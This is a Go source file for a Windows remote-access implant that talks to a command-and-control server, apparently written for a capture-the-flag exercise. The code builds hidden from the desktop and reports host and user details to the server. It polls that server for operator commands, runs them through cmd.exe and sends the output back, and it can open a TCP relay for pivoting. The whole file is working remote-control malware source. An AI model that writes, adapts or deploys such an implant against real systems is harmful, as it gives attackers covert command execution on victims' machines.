package main

// Build desde Ubuntu (cross-compile):
//   CGO_ENABLED=0 GOOS=windows GOARCH=amd64 go build \
//     -ldflags="-s -w -H windowsgui -X main.C2URL=http://IP:8080 -X main.APIKey=CTF_API_KEY_2024" \
//     -o implant.exe .

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"os"
	"os/exec"
	"os/signal"
	"runtime"
	"strings"
	"syscall"
	"time"
)

// Overridable at compile time via -ldflags "-X main.C2URL=... -X main.APIKey=..."
var (
	C2URL  = "http://127.0.0.1:8080"
	APIKey = "CTF_API_KEY_2024"
)

const (
	heartbeatInterval = 30 * time.Second
	pollInterval      = 5 * time.Second
	reconnectDelay    = 10 * time.Second
	cmdTimeout        = 60 * time.Second
	cwdMarker         = "ALPAC2CWD"
)

// ─────────────────── Types ───────────────────

type registerReq struct {
	Hostname     string `json:"hostname"`
	OS           string `json:"os"`
	User         string `json:"user"`
	Architecture string `json:"architecture"`
}

type registerResp struct {
	SessionID string `json:"session_id"`
}

type task struct {
	ID      string `json:"id"`
	Command string `json:"command"`
	CWD     string `json:"cwd"`
}

type taskResult struct {
	TaskID string `json:"task_id"`
	Status string `json:"status"`
	Output string `json:"output,omitempty"`
	Error  string `json:"error,omitempty"`
	NewCWD string `json:"new_cwd,omitempty"`
}

// ─────────────────── HTTP ────────────────────

var httpClient = &http.Client{Timeout: 15 * time.Second}

func post(path string, body any) ([]byte, error) {
	data, _ := json.Marshal(body)
	req, err := http.NewRequest(http.MethodPost, C2URL+path, bytes.NewReader(data))
	if err != nil {
		return nil, err
	}
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("X-API-Key", APIKey)
	req.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)")
	resp, err := httpClient.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()
	return io.ReadAll(resp.Body)
}

func get(path string) ([]byte, error) {
	req, err := http.NewRequest(http.MethodGet, C2URL+path, nil)
	if err != nil {
		return nil, err
	}
	req.Header.Set("X-API-Key", APIKey)
	req.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)")
	resp, err := httpClient.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()
	return io.ReadAll(resp.Body)
}

// ─────────────────── System info ─────────────────────

func gatherInfo() registerReq {
	hostname, _ := os.Hostname()

	user := os.Getenv("USERNAME")
	if user == "" {
		user = os.Getenv("USER")
	}
	if user == "" {
		user = "unknown"
	}

	// domain\user if domain joined
	domain := os.Getenv("USERDOMAIN")
	if domain != "" && domain != hostname {
		user = domain + "\\" + user
	}

	osVersion := "Windows"
	if v := os.Getenv("OS"); v != "" {
		osVersion = v
	}
	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer cancel()
	out, err := exec.CommandContext(ctx, "cmd", "/C", "ver").Output()
	if err == nil && len(out) > 0 {
		osVersion = string(bytes.TrimSpace(out))
	}

	return registerReq{
		Hostname:     hostname,
		OS:           osVersion,
		User:         user,
		Architecture: runtime.GOARCH,
	}
}

func localIP() string {
	conn, err := net.Dial("udp", "8.8.8.8:80")
	if err != nil {
		return "unknown"
	}
	defer conn.Close()
	return conn.LocalAddr().(*net.UDPAddr).IP.String()
}

// ─────────────────── CWD helpers ─────────────────────

// buildWrappedCmd prepares a CMD command so every task starts from the
// tab-specific CWD and then reports the resulting CWD back to the server.
//
// Keep this as a single cmd.exe line. Do NOT wrap the operator command in
// parentheses: `(dir C:\)` is parsed incorrectly by cmd.exe because the
// closing parenthesis is treated as part of the path. This broke commands like
// `dir C:\` and could poison the stored CWD for later tasks.
func buildWrappedCmd(command, cwd string) string {
	command = strings.TrimSpace(command)
	if command == "" {
		command = "cd"
	}

	// Force the CWD marker onto its own line. The extra `echo.` mirrors the Linux
	// implant behavior of inserting a newline before the marker, which keeps
	// parseCWD from eating real command output when a command does not end in \n.
	suffix := " & echo. & echo " + cwdMarker + "%CD%"

	if cwd != "" {
		// The CWD value comes from our own previous %CD% marker, but strip quotes
		// before embedding it between quotes. Use `&` instead of `&&` so a stale or
		// invalid stored CWD does not prevent simple recovery commands like whoami.
		safeCWD := strings.ReplaceAll(cwd, `"`, "")
		return `cd /d "` + safeCWD + `" 2>NUL & ` + command + suffix
	}

	return command + suffix
}

// parseCWD strips the ALPAC2CWD marker line from output and returns it.
func parseCWD(output string) (cleaned, newCWD string) {
	// Normalize line endings first. Windows cmd output is usually CRLF, while the
	// server/dashboard handle LF fine.
	output = strings.ReplaceAll(output, "\r\n", "\n")
	output = strings.ReplaceAll(output, "\r", "\n")

	lines := strings.Split(output, "\n")
	var keep []string
	for _, line := range lines {
		bare := strings.TrimSpace(line)
		if strings.HasPrefix(bare, cwdMarker) {
			newCWD = strings.TrimSpace(strings.TrimPrefix(bare, cwdMarker))
			continue
		}
		keep = append(keep, line)
	}

	cleaned = strings.TrimRight(strings.Join(keep, "\n"), "\n")
	return
}

// ─────────────────── Command execution ───────────────

func (imp *implant) isTaskCancelled(taskID string) bool {
	body, err := get("/api/tasks/" + taskID + "/status")
	if err != nil {
		return false
	}
	var resp map[string]string
	if err := json.Unmarshal(body, &resp); err != nil {
		return false
	}
	return resp["status"] == "cancelled"
}

func (imp *implant) executeCommand(taskID, command string) (status, output, errOutput string) {
	ctx, cancel := context.WithTimeout(context.Background(), cmdTimeout)
	defer cancel()

	cmd := exec.CommandContext(ctx, "cmd", "/C", command)
	var stdout, stderr bytes.Buffer
	cmd.Stdout = &stdout
	cmd.Stderr = &stderr

	if err := cmd.Start(); err != nil {
		return "error", "", err.Error()
	}

	waitDone := make(chan struct{})
	go func() {
		ticker := time.NewTicker(3 * time.Second)
		defer ticker.Stop()
		for {
			select {
			case <-waitDone:
				return
			case <-ticker.C:
				if imp.isTaskCancelled(taskID) {
					cancel()
					return
				}
			}
		}
	}()

	runErr := cmd.Wait()
	close(waitDone)

	out := stdout.String()
	errStr := stderr.String()

	if ctx.Err() == context.DeadlineExceeded {
		return "error", out, fmt.Sprintf("command timed out after %v", cmdTimeout)
	}
	if imp.isTaskCancelled(taskID) {
		return "cancelled", out, "killed by operator"
	}
	if runErr != nil {
		return "error", out, fmt.Sprintf("%v\n%s", runErr, errStr)
	}
	return "completed", out, errStr
}

// ─────────────────── Relay (TCP forwarder → C2) ──────

const relayPrefix = "__relay__:"

func c2TCPAddr() string {
	u, err := url.Parse(C2URL)
	if err != nil || u.Host == "" {
		return ""
	}
	if u.Port() != "" {
		return u.Host
	}
	if u.Scheme == "https" {
		return u.Hostname() + ":443"
	}
	return u.Hostname() + ":80"
}

func relayConn(src net.Conn, dst string) {
	defer src.Close()
	dstConn, err := net.DialTimeout("tcp", dst, 10*time.Second)
	if err != nil {
		return
	}
	defer dstConn.Close()
	done := make(chan struct{}, 2)
	go func() { io.Copy(dstConn, src); done <- struct{}{} }()
	go func() { io.Copy(src, dstConn); done <- struct{}{} }()
	<-done
}

func startRelay(port string) error {
	addr := c2TCPAddr()
	if addr == "" {
		return fmt.Errorf("cannot parse C2 address from %s", C2URL)
	}
	ln, err := net.Listen("tcp", ":"+port)
	if err != nil {
		return err
	}
	go func() {
		defer ln.Close()
		for {
			conn, err := ln.Accept()
			if err != nil {
				return
			}
			go relayConn(conn, addr)
		}
	}()
	return nil
}

// ─────────────────── Implant ─────────────────────────

type implant struct {
	sessionID string
	quit      chan struct{}
}

func (imp *implant) register() bool {
	resp, err := post("/api/sessions/register", gatherInfo())
	if err != nil {
		return false
	}
	var r registerResp
	if err := json.Unmarshal(resp, &r); err != nil || r.SessionID == "" {
		return false
	}
	imp.sessionID = r.SessionID
	return true
}

func (imp *implant) heartbeatLoop() {
	t := time.NewTicker(heartbeatInterval)
	defer t.Stop()
	for {
		select {
		case <-imp.quit:
			return
		case <-t.C:
			post("/api/sessions/"+imp.sessionID+"/heartbeat", map[string]string{})
		}
	}
}

func (imp *implant) taskLoop() {
	t := time.NewTicker(pollInterval)
	defer t.Stop()
	for {
		select {
		case <-imp.quit:
			return
		case <-t.C:
			imp.processTasks()
		}
	}
}

func (imp *implant) processTasks() {
	body, err := get("/api/sessions/" + imp.sessionID + "/tasks")
	if err != nil {
		return
	}
	var tasks []task
	if err := json.Unmarshal(body, &tasks); err != nil || len(tasks) == 0 {
		return
	}
	for _, t := range tasks {
		post("/api/tasks/"+t.ID+"/start", map[string]string{})
		result := taskResult{TaskID: t.ID}

		if strings.HasPrefix(t.Command, relayPrefix) {
			port := strings.TrimPrefix(t.Command, relayPrefix)
			if err := startRelay(port); err != nil {
				result.Status = "error"
				result.Error = err.Error()
			} else {
				result.Status = "completed"
				result.Output = fmt.Sprintf("Relay active on :%s → %s", port, C2URL)
			}
		} else {
			// Wrap command: cd into stored CWD first, then report resulting CWD
			wrapped := buildWrappedCmd(t.Command, t.CWD)
			status, rawOut, errStr := imp.executeCommand(t.ID, wrapped)
			cleaned, newCWD := parseCWD(rawOut)
			result.Status = status
			result.Output = cleaned
			result.Error = errStr
			result.NewCWD = newCWD
		}
		post("/api/tasks/result", result)
	}
}

func (imp *implant) run() {
	sigs := make(chan os.Signal, 1)
	signal.Notify(sigs, syscall.SIGINT, syscall.SIGTERM)
	go func() { <-sigs; close(imp.quit) }()

	for {
		select {
		case <-imp.quit:
			return
		default:
		}
		if !imp.register() {
			select {
			case <-imp.quit:
				return
			case <-time.After(reconnectDelay):
				continue
			}
		}
		go imp.heartbeatLoop()
		imp.taskLoop()
	}
}

func main() {
	if v := os.Getenv("C2_URL"); v != "" {
		C2URL = v
	}
	if v := os.Getenv("C2_APIKEY"); v != "" {
		APIKey = v
	}
	if len(os.Args) >= 2 {
		C2URL = os.Args[1]
	}
	if len(os.Args) >= 3 {
		APIKey = os.Args[2]
	}

	imp := &implant{quit: make(chan struct{})}
	imp.run()
}
